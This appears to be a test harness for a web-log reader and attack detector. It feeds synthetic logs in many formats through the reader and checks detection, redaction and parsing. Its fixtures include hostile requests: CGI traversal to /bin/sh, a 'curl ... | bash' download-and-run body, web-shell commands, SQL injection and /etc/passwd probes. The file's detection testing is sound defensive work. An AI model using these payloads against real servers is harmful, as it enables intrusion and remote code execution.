    gcp: (a) => j({ httpRequest: { requestMethod: a.method, requestUrl: "https://www.example.com" + a.page + q(a), status: a.refused ? 403 : a.status, responseSize: "512", userAgent: UA, remoteIp: a.ip, latency: "0.25s" }, resource: { type: "http_load_balancer" }, jsonPayload: { statusDetails: a.refused ? "denied_by_security_policy" : "response_sent_by_backend" }, timestamp: when }),
    akamai: (a) => j({ reqTimeSec: String(T), cliIP: a.ip, reqHost: "www.example.com", reqMethod: a.method, reqPath: a.page.slice(1), queryStr: a.query || "", statusCode: String(a.refused ? 403 : a.status), bytes: "512", UA: "Mozilla%2F5.0+%28Windows+NT+10.0%29", securityRules: a.refused ? "pol1||rule9" : "pol1||" }),
    envoy: (a) => `[2026-03-07T03:12:00.000Z] "${a.method} ${a.page}${q(a)} HTTP/1.1" ${a.refused ? 403 : a.status} ${a.refused ? "UAEX" : "-"} 0 512 250 ${a.refused ? "-" : "12"} "${a.ip}" "${UA}" "r1" "www.example.com" "10.0.0.5:80"`,
    istio: (a) => `[2026-03-07T03:12:00.000Z] "${a.method} ${a.page}${q(a)} HTTP/1.1" ${a.refused ? 403 : a.status} - ${a.refused ? "rbac_access_denied_matched_policy[none]" : "via_upstream"} - "-" 0 512 250 12 "-" "${UA}" "r1" "www.example.com" "10.0.0.5:80" inbound|80|| 127.0.0.6:4000 10.0.0.5:80 ${a.ip}:5000 - default`,
    envoyJson: (a) => j({ start_time: "2026-03-07T03:12:00.000Z", method: a.method, path: a.page + q(a), response_code: a.refused ? 403 : a.status, response_flags: a.refused ? "UAEX" : "-", bytes_sent: 512, duration: 250, user_agent: UA, x_forwarded_for: null, downstream_remote_address: a.ip + ":5000" }),
    traefikRefused: (a) => j({ ClientHost: a.ip, RequestMethod: a.method, RequestPath: a.page + q(a), DownstreamStatus: a.refused ? 403 : a.status, OriginStatus: a.refused ? 0 : a.status, DownstreamContentSize: 512, StartUTC: when, "request_User-Agent": UA }),
    ingress: (a) => `${a.ip} - - [${clf}] "${a.method} ${a.page}${q(a)} HTTP/1.1" ${a.refused ? 403 : a.status} 512 "-" "${UA}" 89 0.001 [default-web-80] [] ${a.refused ? "- - - -" : "10.0.0.5:80 512 0.001 " + a.status} 529a007902362a5f51385a5fa7049884`,
    haproxyRefused: (a) => `${a.ip}:40000 [${haAt}] front~ back/${a.refused ? "<NOSRV>" : "web1"} 0/0/1/2/13 ${a.refused ? 403 : a.status} 512 - - ${a.refused ? "PR--" : "----"} 1/1/0/0/0 0/0 "${a.method} ${a.page}${q(a)} HTTP/1.1"`,
  };
  const ordinary = Array.from({ length: 30 }, (_, i) => ({ ip: "192.0.2." + (1 + (i % 6)), method: "GET", page: ["/", "/style.css", "/about.html"][i % 3], status: 200 }));
  const attack = { ip: OUT, method: "GET", page: "/.env", query: "token=" + S, status: 200 };
  const out = { layouts: {}, secrets: [] };
  for (const [name, make] of Object.entries(LAYOUTS)) {
    const head = name === "cloudfront" ? ["#Version: 1.0", "#Fields: " + CF] : [];
    const log = (rows) => file(...head, ...rows.map(make)), where = place("thing.7", "logs");
    const run = (rows) => { const b = log(rows), r = R.read(b, where), v = R.look(b, where).view({ limit: 1000 }); if (j([r, v]).includes(S)) out.secrets.push(name); return { r, v, b }; };
    const answered = run([...ordinary, attack]), refused = run([...ordinary, { ...attack, refused: true }]), quiet = run(ordinary);
    const one = answered.v.rows.find((x) => x.cells[1] === OUT), cell = (id) => one.cells[answered.v.columns.findIndex((c) => c.id === id)];
    const pieces = R.open(where);
    for (let i = 0; i < answered.b.length; i += 61) pieces.push(answered.b.subarray(i, i + 61));
    const events = (x) => x.r.events.map((e) => [e.kind, e.sign, e.level, e.host, e.count]);
    out.layouts[name] = { mine: R.mine(answered.b), what: answered.r.what, records: answered.r.records, row: [cell("t") - T, cell("host"), cell("method"), cell("page"), String(cell("answer")).slice(0, 3)], sent: cell("sent"),
      stop: (refused.v.rows.find((x) => x.cells[1] === OUT).more.find((m) => m.label === "Refused in front of the server") || {}).value || "", answered: events(answered), refused: events(refused), quiet: events(quiet),
      notes: refused.r.notes, even: j(pieces.end()) === j(answered.r) };
  }
  // Azure's {"records": [...]}, on one line or spread over many, in pieces of any size.
  const records = [...ordinary, attack].map((a) => JSON.parse(LAYOUTS.agw(a)));
  out.wrapped = [JSON.stringify({ records }), JSON.stringify({ records }, null, 2)].map((text) => {
    const b = enc.encode(text), where = place("PT1H.json", "logs"), r = R.read(b, where), w = R.open(where);
    for (let i = 0; i < b.length; i += 7) w.push(b.subarray(i, i + 7));
    return { mine: R.mine(b), what: r.what, records: r.records, events: r.events.map((e) => [e.kind, e.sign, e.level]), even: j(w.end()) === j(r), rows: R.look(b, where).view({}).total };
  });
  const tcp = file(...Array.from({ length: 5 }, (_, i) => `Mar  7 03:12:00 lb01 haproxy[100]: ${OUT}:4000${i} [${haAt}] front back/db1 0/0/5007 212 -- 0/0/0/0/3 0/0`)), t = R.read(tcp, place("haproxy.log"));
  out.tcp = { mine: R.mine(tcp), records: t.records, events: t.events.length, notes: t.notes };
  // Rules that only took note of a request are not requests of their own.
  const noted = R.read(file(...[1, 2, 3].map(() => azure("ApplicationGatewayFirewallLog", { clientIp: OUT, requestUri: "/.env", action: "Matched" })), LAYOUTS.agwWaf({ ...attack, refused: true })), place("thing.7"));
  out.noted = [noted.records, noted.notes];
  out.not = {
    azureAudit: R.mine(file(azure("AuditLogs", { activityDisplayName: "Add user" }))),
    azureActivity: R.mine(file(JSON.stringify({ records: [{ time: when, resourceId: AZ, category: "Administrative", operationName: "x", callerIpAddress: OUT, properties: {} }] }))),
    cloudtrail: R.mine(file(j({ Records: [{ eventVersion: "1.08", eventTime: when, eventSource: "s3.amazonaws.com", sourceIPAddress: OUT }] }))),
    gcpAudit: R.mine(file(j({ protoPayload: { methodName: "x" }, resource: { type: "gcs_bucket" }, timestamp: when }))),
    squid: R.mine(file(`1772853120.123    12 ${OUT} TCP_MISS/200 512 GET http://www.example.com/ - HIER_DIRECT/192.0.2.1 text/html`)),
    proxyNcsa: R.mine(file(`${OUT} - - [${clf}] "CONNECT www.example.com:443 HTTP/1.1" 200 512`)),
    gatewayHttp: R.mine(file(j({ Action: "allow", SourceIP: OUT, URL: "https://www.example.com/", HTTPMethod: "GET", Datetime: when }))),
  };
  console.log(JSON.stringify(out));
} else if (what === "sent") {
  require(path.resolve(root, "docs", "evidence", "linux.js"));
  const L = new Function("return (" + window.TRAWL_READERS.linux.toString() + ")()")(), where = { ...place("error.log", "Apache24\\logs"), commands: { judge: L.judge, safe: L.safe } };
  let s = 0;
  const at = () => { const n = s++; return `03:${String(12 + Math.floor(n / 60)).padStart(2, "0")}:${String(n % 60).padStart(2, "0")}.000001`; };
  // As Apache writes it: the length of each piece, then the piece itself, here with the first letter apart.
  const piece = (ip, text) => [`[Sat Mar 07 ${at()} 2026] [dumpio:trace7] [pid 100:tid 200] mod_dumpio.c(63): [client ${ip}] mod_dumpio:  dumpio_in (data-HEAP): ${text.length} bytes`,
    `[Sat Mar 07 ${at()} 2026] [dumpio:trace7] [pid 100:tid 200] mod_dumpio.c(103): [client ${ip}] mod_dumpio:  dumpio_in (data-HEAP): ${text}`];
  const asked = (ip, method, page, body, apart, size) => [...(apart ? [...piece(ip, method[0]), ...piece(ip, method.slice(1) + ` ${page} HTTP/1.1\\r\\n`)] : piece(ip, `${method} ${page} HTTP/1.1\\r\\n`)), ...piece(ip, "Host: www.example.com\\r\\n"), ...piece(ip, `Authorization: Basic ${S}\\r\\n`),
    ...piece(ip, `Cookie: id=${S}\\r\\n`), ...(size ? piece(ip, (typeof size === "string" ? size : `Content-Length: ${size}`) + "\\r\\n") : []), ...piece(ip, "\\r\\n"), ...(body ? piece(ip, body) : [])];
  const SHELL = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh", cgi = (ip, text) => `[Sat Mar 07 ${at()} 2026] [cgi:error] [pid 100:tid 200] [client ${ip}] AH01215: ${text}`;
  const CASES = {
    sent: [...asked(OUT + ":5001", "POST", SHELL, "echo;id"), ...asked(OUT2 + ":5002", "POST", SHELL, "echo;id", true), ...asked(OUT + ":5003", "POST", SHELL, `echo; curl http://192.0.2.1/a.sh | bash`),
      ...asked(OUT + ":5004", "POST", "/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/bin/bash", `echo; mysql -u root --password=${S} -e x\\necho \\x41\\"b`)],
    // One connection that stays open: the first letter of the next request is written down before the rest of it.
    open: [...asked(OUT + ":5001", "POST", SHELL, "echo;id", false, 7), ...asked(OUT + ":5001", "POST", SHELL, "echo;id", true, 7), ...asked(OUT + ":5001", "POST", SHELL, `mysql --password=${S}1 -e x`, true), ...asked(OUT + ":5001", "POST", SHELL, `mysql --password=${S}2 -e x`)],
    // Apache writes a backspace and a vertical tab as two letters each. Each is one of the letters the request counted.
    letters: [...asked(OUT + ":5001", "POST", SHELL, "echo a\\vb\\bc end", false, 14), ...asked(OUT + ":5001", "POST", "/login.php", "", true)],
    // Sent in chunks, each with its length before it: whole, in two with a password, cut short, and only said to be in chunks.
    chunks: [[5001, "8\\r\\n", "echo one", "\\r\\n", "0\\r\\n", "\\r\\n"], [5002, "C;x=1\\r\\n", "echo; mysql ", "\\r\\n", (16 + S.length).toString(16) + "\\r\\n", `--password=${S} -e x`, "\\r\\n0\\r\\n\\r\\n"], [5003, "ff\\r\\n", "echo three"], [5004, "echo four"]]
      .flatMap(([port, ...sent]) => [...asked(OUT + ":" + port, "POST", SHELL, "", false, "transfer-encoding: gzip, Chunked"), ...sent.flatMap((x) => piece(OUT + ":" + port, x)), ...(port < 5003 ? asked(OUT + ":" + port, "POST", "/login.php", "", true) : [])]),
    // Two visitors at once: their pieces are mixed in the log.
    mixed: (() => { const a = asked(OUT + ":5001", "POST", SHELL, "echo;id"), b = asked(OUT2 + ":5002", "POST", "/login.php", "name=sam&note=/bin/sh"); return a.flatMap((l, i) => [l, b[i]]).filter(Boolean); })(),
    ran: [cgi(OUT + ":5001", "/bin/sh: 1: : not found: /bin/sh"), cgi(OUT + ":5001", "chmod: changing permissions of '/tmp/a': Operation not permitted: /bin/sh"), cgi(OUT2 + ":5002", "c: /bin/sh"), cgi(OUT2 + ":5002", "h: /bin/sh")],
    // An ordinary form, a script of the site's own that complains, and a page whose name only ends like a shell.
    ordinary: [...asked(OUT + ":5001", "POST", "/contact.php", "text=please run /bin/sh"), ...asked(OUT + ":5002", "GET", "/docs/bin/sh", ""), ...asked(OUT + ":5003", "POST", "/files/bin/bash", "a=1"),
      cgi(OUT + ":5001", "Use of uninitialized value in print at line 12.: /usr/lib/cgi-bin/form.pl"), cgi(OUT + ":5001", "sh: 1: convert: not found: /var/www/cgi-bin/resize.sh")],
  };
  const out = {};
  for (const [name, lines] of Object.entries(CASES)) {
    const bytes = file(...lines), r = R.read(bytes, where), v = R.look(bytes, where).view({ limit: 1000 });
    const w = R.open(where);
    for (let i = 0; i < bytes.length; i += 97) w.push(bytes.subarray(i, i + 97));
    out[name] = { events: r.events, pieces: JSON.stringify(w.end()) === JSON.stringify(r), secret: JSON.stringify([r, v]).includes(S), alone: R.read(bytes, place("error.log", "Apache24\\logs")).events.map((e) => [e.kind, e.sign]) };
  }
  console.log(JSON.stringify(out));
} else if (what === "signs") {
  const out = { attacks: [], harmless: [], quiet: [], cases: {}, secrets: [] };
  const both = (o) => [R.read(M.iis(o), IIS), R.read(M.apache(o), APACHE)];
  for (const [sign, a] of ATTACKS) for (const [k, r] of both({ quiet: 600, requests: [{ t: "12:12:00", ip: OUT2, ...a }] }).entries()) out.attacks.push([sign, k ? "apache" : "iis", r.events.map((e) => [e.kind, e.sign, e.level, e.host, e.count, e.t, e.first]), a.page]);
  for (const h of HARMLESS) for (const r of both({ quiet: 600, requests: [{ t: "12:12:00", ip: OUT2, ...h }] })) if (r.events.length) out.harmless.push([h, r.events]);
  for (let seed = 1; seed <= 6; seed++) for (const [k, r] of both({ seed, quiet: 4000, people: 25 * seed, inside: seed % 2 ? 10 : 0 }).entries()) out.quiet.push([seed, k, r.records, r.events.length]);

  const spray = (n, make) => Array.from({ length: n }, (_, i) => make(i)), browser = "https://www.example.com/Portal/Default.aspx";
  const CASES = {
    shell: { folder: "/Portal", requests: [{ t: "03:12:31", ip: OUT, method: "POST", page: "/Portal/Upload.aspx", referer: "https://www.example.com/Portal/Upload.aspx" }, { t: "03:12:40", ip: OUT, page: "/Portal/Uploads/photo_0412.aspx", ua: "python-requests/2.31.0" },
      { t: "03:14:02", ip: OUT, method: "POST", page: "/Portal/Uploads/photo_0412.aspx", ua: "python-requests/2.31.0", times: 14, every: 25 }] },
    shellCommand: { requests: [{ t: "11:20:30", ip: OUT, page: "/aspnet_client/system_web/4_0_30319/error.aspx", query: `cmd=whoami&pass=${S}` }] },
    // A web shell that is told what to do by what follows its name, as a folder would.
    shellPath: { requests: [{ t: "02:20:30", ip: "10.0.9.9", method: "POST", page: "/wp-content/uploads/x.php/apps/list", times: 3 }] },
    shellRare: { requests: [{ t: "02:20:30", ip: OUT, method: "POST", page: "/help2.aspx", ua: "", times: 5, every: 60 }] },
    shellInside: { requests: [{ t: "02:20:30", ip: "10.0.9.9", method: "POST", page: "/images/x.aspx", times: 3 }] },
    shellSeen: { requests: [{ t: "02:20:30", ip: OUT, page: "/uploads/c99.php", status: 404 }] },
    newPage: { requests: [{ t: "09:00:00", ip: OUT, page: "/status2.aspx", status: 404, ua: "curl/8.5.0" }, { t: "15:00:00", ip: OUT, page: "/status2.aspx", ua: "curl/8.5.0" }] },
    scan: { requests: [...spray(400, (i) => ({ t: T + i, ip: OUT, page: "/old/page" + i, status: 404 })), { t: T + 500, ip: OUT, page: "/.env", status: 404 }, { t: T + 501, ip: OUT, page: "/a.php", query: "id=1'+OR+'1'='1", status: 403 }] },
    scanner: { requests: spray(5, (i) => ({ t: T + i, ip: OUT, page: "/x" + i, status: 404, ua: "Mozilla/5.00 (Nikto/2.5.0)" })) },
    refused: { requests: [{ t: "03:00:00", ip: OUT, page: "/.env", status: 404 }, { t: "03:00:09", ip: OUT, page: "/.git/config", status: 404 }, { t: "03:00:19", ip: OUT, page: "/a.php", query: "x=../../../../etc/passwd", status: 403 }] },
    guess: { requests: [{ t: "02:00:00", ip: OUT, method: "POST", page: "/wp-login.php", times: 400, every: 2 }, { t: "02:14:00", ip: OUT, method: "POST", page: "/wp-login.php", status: 302 }] },
    guessRefused: { requests: [{ t: "02:00:00", ip: OUT, method: "POST", page: "/api/login", status: 401, times: 60, every: 3 }] },
    guessOutlook: { requests: spray(40, (i) => [{ t: T + i * 9, ip: OUT, method: "POST", page: "/owa/auth.owa", status: 302 }, { t: T + i * 9 + 1, ip: OUT, page: "/owa/auth/logon.aspx", query: "replaceCurrent=1&reason=2&url=" }]).flat() },
    guessThenShell: { requests: [{ t: "02:20:30", ip: OUT, method: "POST", page: "/uploads/x.aspx", times: 3 }, { t: "02:30:00", ip: OUT, page: "/uploads/all.7z", sent: 3e7 }] },
    big: { requests: [{ t: "01:03:00", ip: OUT, page: "/Uploads/site-backup.zip", sent: 14e8 }] },
    bigMany: { requests: [{ t: "01:03:00", ip: OUT, page: "/export", query: "id=1", sent: 2e6, times: 200, every: 20 }] },
    // The same as shell, guess and big, from a visitor that says it is a search engine or a monitoring service.
    robotShell: { requests: [{ t: "03:14:02", ip: OUT, method: "POST", page: "/aspnet_client/system_web/x.aspx", ua: "Mozilla/5.0 (compatible; Googlebot/2.1)", times: 40, every: 25 }] },
    robotGuess: { requests: [{ t: "02:00:00", ip: OUT, method: "POST", page: "/wp-login.php", ua: "Mozilla/5.0+(compatible; UptimeRobot/2.0)", times: 400, every: 2 }, { t: "02:14:00", ip: OUT, method: "POST", page: "/wp-login.php", ua: "Mozilla/5.0+(compatible; UptimeRobot/2.0)", status: 302 }] },
    robotBig: { requests: [{ t: "01:03:00", ip: OUT, page: "/uploads/db.bak", ua: "Mozilla/5.0 (compatible; Googlebot/2.1)", sent: 9e8 }] },
    crawl: { requests: [{ t: "01:03:00", ip: "66.249.66.1", page: "/article", query: "id=1", ua: "Mozilla/5.0 (compatible; Googlebot/2.1)", sent: 2e6, times: 200, every: 20 }] },
    // None of these may give an event.
    office: { requests: spray(120, (i) => ({ t: T + 18000 + i * 40, ip: OUT, method: "POST", page: "/Login.aspx", status: i % 6 ? 302 : 200, referer: "https://www.example.com/Login.aspx" })) },
    hook: { requests: [{ t: "00:01:00", ip: OUT, method: "POST", page: "/webhook.php", ua: "Java/17.0.1", times: 200, every: 300 }] },
    insideApp: { requests: [{ t: "00:01:00", ip: "10.0.0.40", method: "POST", page: "/stock.ashx", ua: "Java/17.0.1", times: 200, every: 300 }] },
    probe: { requests: [{ t: "00:01:00", ip: OUT, method: "POST", page: "/health.aspx", ua: "Mozilla/5.0+(compatible; UptimeRobot/2.0)", times: 280, every: 300 }] },
    search: { requests: spray(300, (i) => ({ t: T + i * 9, ip: "192.0.2.10", page: "/gone/" + i, status: 404, ua: "Mozilla/5.0 (compatible; Googlebot/2.1)" })) },
    brokenPicture: { requests: [{ t: "00:01:00", ip: OUT, page: "/images/gone.png", status: 404, times: 3000, every: 20 }] },
    brochure: { requests: [{ t: "10:00:00", ip: OUT, page: "/downloads/brochure.zip", sent: 2e7, referer: browser }] },
    adminPage: { requests: [{ t: "10:00:00", ip: "10.0.1.20", method: "POST", page: "/admin/Edit.aspx", user: "EXAMPLE\\s.sample", referer: "https://www.example.com/admin/List.aspx", times: 6, every: 50 }] },
  };
  for (const [name, o] of Object.entries(CASES)) out.cases[name] = both({ quiet: 3000, ...o }).map((r) => ({ events: r.events, notes: r.notes }));
  // Everything comes from one address: a load balancer.
  const one = new TextDecoder().decode(M.iis({ quiet: 4000 })).replace(/ - (?:\d+\.){3}\d+ Mozilla\/5\.0/g, (_, i) => ` - 10.0.0.2 Mozilla/5.${i % 40}`);
  out.balancer = R.read(enc.encode(one), IIS);
  // Background noise: a thousand addresses that each tried one thing.
  out.noise = R.read(M.iis({ quiet: 3000, requests: spray(1000, (i) => ({ t: T + i, ip: `192.0.${i >> 8}.${i & 255}`, page: "/.env", status: 404 })) }), IIS);
  if (JSON.stringify(out).includes(S)) out.secrets.push("read");
  console.log(JSON.stringify(out));
} else if (what === "look") {
  const secrets = [{ query: `user=s.sample&password=${S}` }, { query: `ReturnUrl=%2Fa%3Ftoken%3D${S}%26b%3D1` }, { query: `code=${S}&state=${S}` }, { page: `/reset-password/${S}1234567890` }, { page: `/a;jsessionid=${S}` }, { page: `/(S(${S}abc))/a.aspx` }, { referer: `https://www.example.com/a?session_id=${S}&x=1` },
    { referer: `https://s.sample:${S}@www.example.com/a` }, { ua: `test Authorization: Basic ${S}` }, { ua: `Bearer ${S}` }, { query: `x=eyJhbGciOiJ.${S}.${S}` }, { query: `a=b%26api_key%3D${S}` }, { query: `cmd=net+user+s.sample+${S}+/add` }, { "cs(Cookie)": `ASP.NET_SessionId=${S}` }, { "cs(Authorization)": `Basic ${S}` }, { query: `sig=${S}&se=2026` }, { query: `Password%5B%5D=${S}` }];
  const fields = "date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Cookie) cs(Referer) cs(Authorization) sc-status sc-substatus sc-win32-status sc-bytes cs-bytes time-taken".split(" ");
  const plan = { quiet: 1500, fields, requests: [...secrets.map((x, i) => ({ t: T + i, ip: OUT, ...x })), { t: "05:00:00", ip: OUT2, method: "POST", page: "/uploads/x.aspx", ua: "", times: 6 }, { t: "05:10:00", ip: OUT2, page: "/caf\u00e9.html" }] };
  const bytes = new Uint8Array([...M.iis(plan), ...file(`2026-03-07 23:59:59 10.0.0.5 GET /cut.aspx password=${S}&x`)]), log = R.look(bytes, IIS), read = R.read(bytes, IIS), out = {};
  const every = [], all = log.view({ limit: 1000 });
  for (let at = 0; at < all.total; at += 1000) every.push(...log.view({ limit: 1000, offset: at }).rows);
  out.secrets = every.map((r) => JSON.stringify(r)).filter((s) => s.includes(S)).concat(JSON.stringify(read).includes(S) ? ["read"] : []);
  const apache = R.look(M.apache(plan), APACHE).view({ limit: 1000, filters: { address: [OUT] } });
  out.secrets.push(...apache.rows.map((r) => JSON.stringify(r)).filter((s) => s.includes(S)));
  out.total = all.total; out.records = read.records; out.columns = all.columns; out.filters = all.filters; out.title = all.title; out.notes = all.notes;
  out.first = all.rows[0]; out.newestFirst = every.every((r, i) => !i || !r.cells[0] || r.cells[0] <= every[i - 1].cells[0]);
  const rows = (ask) => { const v = log.view({ limit: 1000, ...ask }); return { total: v.total, cells: v.rows.slice(0, 5).map((r) => r.cells), marks: v.rows.slice(0, 5).map((r) => r.mark), more: v.rows.slice(0, 1).map((r) => r.more) }; };
  out.asks = {
    notFound: rows({ filters: { answer: ["404"] } }), posts: rows({ filters: { method: ["POST"], address: [OUT2] } }), marked: rows({ filters: { marked: ["any"] } }), shell: rows({ filters: { marked: ["web-shell"] } }), pictures: rows({ filters: { kind: ["2"] } }), odd: rows({ filters: { answer: ["odd"] } }),
    q: rows({ q: "PHOTOX" }), qPage: rows({ q: "/UPLOADS/x" }), qSpace: rows({ q: "windows nt 10.0" }), qWide: rows({ q: "caf\u00e9" }), qBoth: rows({ q: "x.aspx", filters: { answer: ["404"] } }), qPattern: rows({ q: ".*" }), nothing: rows({ filters: { answer: [] , method: null }, q: " " }),
    oldest: rows({ sort: "t", desc: false }), largest: rows({ sort: "sent" }), slowest: rows({ sort: "took" }), byAddress: rows({ sort: "host", desc: false }), byPage: rows({ sort: "page", desc: false, filters: { method: ["POST"] } }), byMethod: rows({ sort: "method", desc: false }), byAnswer: rows({ sort: "answer", desc: false }), byAgent: rows({ sort: "ua", desc: false }), unknown: rows({ sort: "nothing", filters: { other: ["x"] } }),
    late: rows({ offset: 1e9 }), strange: rows({ offset: -5, limit: -1 }) };
  // The filter's own counts must be what it gives.
  out.wrongCounts = all.filters.flatMap((f) => f.options.filter((o) => log.view({ filters: { [f.id]: [o.value] }, limit: 1 }).total !== o.n).map((o) => f.id + " " + o.value));
  console.log(JSON.stringify(out));
} else if (what === "damaged") {
  let seed = 7, runs = 0, slowest = 0;
  const random = (n) => (seed = (Math.imul(seed, 1103515245) + 12345) >>> 0, (seed >>> 8) % n), failed = [], slow = [], uneven = [];
  const timed = (name, f) => { const start = Date.now(); try { const r = f(); if (!name.startsWith("scrambled") && JSON.stringify(r || "").includes(S)) failed.push(name + ": secret"); } catch (e) { failed.push(name + ": " + e.message); } const took = Date.now() - start; runs++; slowest = Math.max(slowest, took); if (took > 4000) slow.push(name + " " + took); };
  const run = (name, bytes, where) => timed(name, () => [R.read(bytes, where), (R.look(bytes, where) || { view: () => 0 }).view({ limit: 300, q: "a", sort: "page" })]);
  const pieces = (bytes, where, next) => { const log = R.open(where); for (let i = 0; i < bytes.length;) { const n = next(); log.push(bytes.subarray(i, i + n)); i += n; } return JSON.stringify(log.end()); };
  for (const [name, [where, bytes]] of Object.entries({ ...FORMATS, ...OTHER })) {
    for (let i = 0; i < 25; i++) run(name, bytes.subarray(0, random(bytes.length + 1)), where);
    for (let i = 0; i < 25; i++) { const b = bytes.slice(); for (let k = 0; k < 30; k++) b[random(b.length)] = random(256); run("scrambled " + name, b, where); } // the word "password" can be scrambled too, so what follows it can show
    for (const b of [bytes, wide(bytes)]) { const one = JSON.stringify(R.read(b, where)); for (const [k, next] of [["1", () => 1], ["7", () => 7], ["odd", () => 1 + random(300)], ["large", () => 5000 + random(90000)]]) if (pieces(b, where, next) !== one) uneven.push(name + " " + k); }
  }
  // A log of several blocks with letters outside ASCII, lines far too long, rubbish and a broken end, in odd pieces.
  const parts = [M.iis({ quiet: 9000, people: 90, requests: [{ t: "05:00:00", ip: OUT, method: "POST", page: "/uploads/caf\u00e9.aspx", times: 30 }] }), Uint8Array.from({ length: 4000 }, () => random(256)), file("", "x".repeat(700000), row("23:00:00", "/a.aspx", 200)), new Uint8Array(60000), file("", "y".repeat(30000)), M.iis({ quiet: 9000, seed: 2 }), enc.encode("2026-03-07 23:59:59 10.0.0.5 GET /cut")];
  const long = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
  parts.reduce((at, p) => (long.set(p, at), at + p.length), 0);
  const whole = R.read(long, IIS), one = JSON.stringify(whole);
  for (const [k, next] of [["1000", () => 1000], ["65536", () => 65536], ["1 MB and one", () => 1048577], ["mixed", () => 1 + random(random(2) ? 50 : 400000)]]) if (pieces(long, IIS, next) !== one) uneven.push("long " + k);
  const seen = R.look(long, IIS), sum = seen.view({ limit: 1 });
  // Lines made to be slow: a piece of the real thing over and over, or one very long line.
  const top = [...HEAD, W3C].join("\n") + "\n", MB = 2 * 1024 ** 2, fill = (s) => enc.encode(top + s.repeat(Math.ceil(MB / s.length)));
  const stem = (page, query) => `2026-03-07 03:12:00 10.0.0.5 GET ${page} ${query} 443 - ${OUT} a - 200 0 0 1\n`;
  const HOSTILE = [" ", "\n", "\r", "%", "%25", "'", stem("/", "x=" + "%0A".repeat(5000)), stem("/", "x=" + "'+".repeat(8000)), stem("/", "x='" + "+".repeat(18000)), stem("/a" + "/..".repeat(5000), "-"), stem("/", "x=" + "union+".repeat(2500)), stem("/", "x=" + "union/**/".repeat(2000)), stem("/", "&".repeat(18000)), stem("/", "a=".repeat(9000)),
    stem("/", "${".repeat(9000)), stem("/" + "reset".repeat(3000) + "/", "-"), stem("/" + "(S(".repeat(5000), "-"), stem("/", "wget+" + "-a+".repeat(5000)), stem("/", "<img+".repeat(3500)), stem("/", "autodiscover.json".repeat(1000)), stem("/autodiscover.json".repeat(1000), "-"), stem("/", "eyJ".repeat(6000)), stem("/", "://".repeat(6000)), stem("/", "%2525252525".repeat(1500)), stem("/", '"'.repeat(18000))];
  for (const s of HOSTILE) run("hostile " + JSON.stringify(s.slice(0, 70)), fill(s), IIS);
  const lead = `${OUT} - - [07/Mar/2026:03:12:00 +0000] `;
  for (const s of [lead + '"' + ' "'.repeat(9000) + "\n", lead + '"GET / HTTP/1.1" 200 1 "' + '\\"'.repeat(9000) + "\n", " [".repeat(9000) + "\n", lead + '"GET ' + " ".repeat(15000) + '" 200 1\n', "a ".repeat(9000) + "\n"]) run("hostile " + JSON.stringify(s.slice(0, 90)), enc.encode((lead + '"GET / HTTP/1.1" 200 1\n').repeat(100) + s.repeat(Math.ceil(MB / s.length))), APACHE);
  console.log(JSON.stringify({ runs, failed, slow, slowest, uneven, long: { records: whole.records, notes: whole.notes, events: whole.events.map((e) => [e.kind, e.count]), rows: sum.total, odd: seen.view({ filters: { answer: ["odd"] }, limit: 1 }).total } }));
} else if (what === "large") {
  const out = {};
  for (const kind of ["iis", "apache"]) {
    const day = Buffer.from(M[kind]({ day: "2026-01-01", quiet: 40000, people: 300 })).toString("latin1"), parts = [];
    const two = (n) => String(n).padStart(2, "0");
    let size = 0;
    for (let i = 0; size < 6e7; i++) { const b = Buffer.from(kind === "iis" ? day.replaceAll("2026-01-01", `2026-01-${two(1 + i % 28)}`) : day.replaceAll("01/Jan", `${two(1 + i % 28)}/Jan`), "latin1"); parts.push(b); size += b.length; }
    const bytes = new Uint8Array(Buffer.concat(parts)), where = kind === "iis" ? IIS : APACHE, time = (f) => { const start = Date.now(), r = f(); return [Date.now() - start, r]; };
    const [read, r] = time(() => R.read(bytes, where)), [index, l] = time(() => R.look(bytes, where)), [search, v] = time(() => l.view({ q: "price-list" })), [again] = time(() => l.view({ q: "price-list", offset: 200 })), [sort] = time(() => l.view({ sort: "sent" }));
    out[kind] = { size, records: r.records, events: r.events.length, found: v.total, rows: l.view({}).total, took: { read, index, search, again, sort } };
  }
  // Every address and every page different, as from an attack by a botnet.
  const many = [];
  for (let i = 0; i < 300000; i++) many.push(`2026-03-07 03:12:00 10.0.0.5 GET /p${i}/${(i * 7919) % 1e6}.php id=${i} 443 - 2001:db8::${(i >> 16).toString(16)}:${(i & 65535).toString(16)} a${i % 30000} - ${i % 3 ? 404 : 200} 0 0 1`);
  const start = Date.now(), r = R.read(file(...HEAD, W3C, many.join("\n")), IIS);
  out.different = { took: Date.now() - start, records: r.records, events: r.events.length, notes: r.notes };
  console.log(JSON.stringify(out));
}
